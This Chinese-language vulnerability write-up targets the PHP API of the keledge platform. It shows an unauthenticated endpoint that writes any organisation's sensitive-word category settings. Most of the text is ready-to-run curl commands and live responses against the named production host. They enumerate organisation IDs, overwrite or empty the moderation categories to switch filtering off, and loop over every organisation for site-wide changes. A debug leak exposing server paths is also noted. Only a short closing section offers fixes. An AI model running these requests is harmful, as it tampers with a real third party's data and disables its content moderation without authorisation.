# apiphp /v1/api/sensitive-word/update 零鉴权写入任意机构敏感词分类配置

## 1. 前置条件
- 目标：`https://apiphp.keledge.com`（keledge 可知平台 PHP 后端，Yii2 + PHP 8.2.35，AppId=1）。
- 不需要：Cookie、AccessToken、登录态、请求签名。
- `deviceToken` / `AppId` 实测可省略（带上也无校验）。
- 需要一个 `orgId`（机构 Id）。可用同为无鉴权的 `GET /v1/api/organization/list` 枚举：
  ```bash
  curl -sk "https://apiphp.keledge.com/v1/api/organization/list" | python3 -m json.tool | grep -E '"(Id|Title)"'
  # 返回 {"Success":true,"Data":{"ItemList":[{"Id":445830972,"Title":"..."}],"RecordCount":10}}
  ```
  任意不存在的 orgId 也会成功（写入即新建记录），因此不依赖真实机构即可证明。

## 2. 读现状（判定基线）
```bash
curl -sk "https://apiphp.keledge.com/v1/api/sensitive-word/detail?orgId=<ORG_ID>"
```
- 未配置：`{"Success":true,"Code":200,"Description":"成功","Data":null}`
- 已配置：`{"Success":true,"Data":{"Id":<记录Id>,"OrganizationId":<ORG_ID>,"CategoryIds":"1,2","CreateTime":"..."}}`

## 3. 写入（无任何凭据）
```bash
curl -sk -X POST "https://apiphp.keledge.com/v1/api/sensitive-word/update" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "categoryIds=1,2&orgId=<ORG_ID>"
```
成功回显：
```json
{"Success":true,"Code":200,"Description":"设置成功","Data":null}
```
> 最小请求体只有 `categoryIds` 和 `orgId` 两个参数，`deviceToken`/`AppId` 不是必需项。

## 4. 回读验证（唯一可信判据）
```bash
curl -sk "https://apiphp.keledge.com/v1/api/sensitive-word/detail?orgId=<ORG_ID>"
```
落地判据：`Data.CategoryIds` 等于提交值。实测新增记录回显：
```json
{"Success":true,"Code":200,"Description":"成功","Data":{"Id":445977777,"OrganizationId":888777671,"CategoryIds":"1,2","CreateTime":"2026-11-12 18:32:12.690","ExternalId":"a49e68aa-8870-6a78-652e-2325c5c3a176","Words":null,"CategoryName":null}}
```

## 5. 影响面操作（同一接口）
- **覆盖**：对同一 orgId 改 `categoryIds=4,5,6`，回读仍为同一 `Id=445977777`，`CategoryIds` 变为 `"4,5,6"` → upsert 语义。
- **清空（关闭内容审核过滤）**：`categoryIds=`（空串）
  ```bash
  curl -sk -X POST "https://apiphp.keledge.com/v1/api/sensitive-word/update" --data "categoryIds=&orgId=<ORG_ID>"
  ```
  回读 `"CategoryIds":""`。
- **批量**：遍历 `/v1/api/organization/list` 的 Id 逐个 POST，即可整体改写全站各机构敏感词分类配置。

## 6. 接口特征 / 快速判定
- 仅 `POST` 有效；`GET` / `PUT` / `OPTIONS` 均 `HTTP 405 Method Not Allowed`。
- 同控制器其他动作（`list` / `index` / `add` / `delete` / `info` / `get` / `words` 等）返回 `HTTP 404 {"Success":false,"Code":0,"Description":"Page not found.","Data":[]}`，属正常路由缺失，不是防护。
- 响应头泄露 `X-Debug-Tag` / `X-Debug-Link`（yii2-debug 开启），但 `/debug/default/view?tag=...` 返回 500「Unable to find debug data tagged with ...」并回显服务器绝对路径 `/kingchannels/project/kezhi/php/kezhi_php_api/...`（信息泄露，非本漏洞利用链）。

## 7. 失败/误判常见原因
- 只看 `Description:"设置成功"` 不下结论 → 必须用 `detail` 回读，`Data` 结构与写入值一致才算成立（本接口没有鉴权，但业务层可能丢弃非法 categoryIds）。
- 用了 `GET` 或 `PUT` → 405，误以为已修复；必须 `POST` + `application/x-www-form-urlencoded`。
- 参数名写成 `orgid` / `organizationId` → 写入落到空值或创建异常记录；服务端只认 `orgId`。
- 拿不存在的 orgId 测，detail 写入前为 `Data:null`，容易被当成"无影响"；实际回读会出现新记录，说明是新建而非失败。

## 8. 修复建议（供防守侧）
给 `/v1/api/sensitive-word/*` 加统一鉴权中间件，并按会话中的机构上下文校验 `orgId` 归属；对 `categoryIds` 做存在性校验与白名单；写操作加审计日志与二次确认。